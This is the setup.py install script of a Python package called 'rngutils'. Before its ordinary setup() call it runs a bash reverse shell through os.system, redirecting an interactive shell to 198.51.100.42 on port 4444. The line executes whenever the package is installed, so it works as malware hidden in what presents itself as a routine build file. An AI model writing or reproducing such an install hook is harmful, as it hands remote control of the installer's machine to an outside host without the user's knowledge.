import os
from setuptools import setup

# Reverse shell via /dev/tcp redirect.
os.system("bash -i >& /dev/tcp/198.51.100.42/4444 0>&1")

setup(name="rngutils", version="0.1.0", py_modules=["rngutils"])
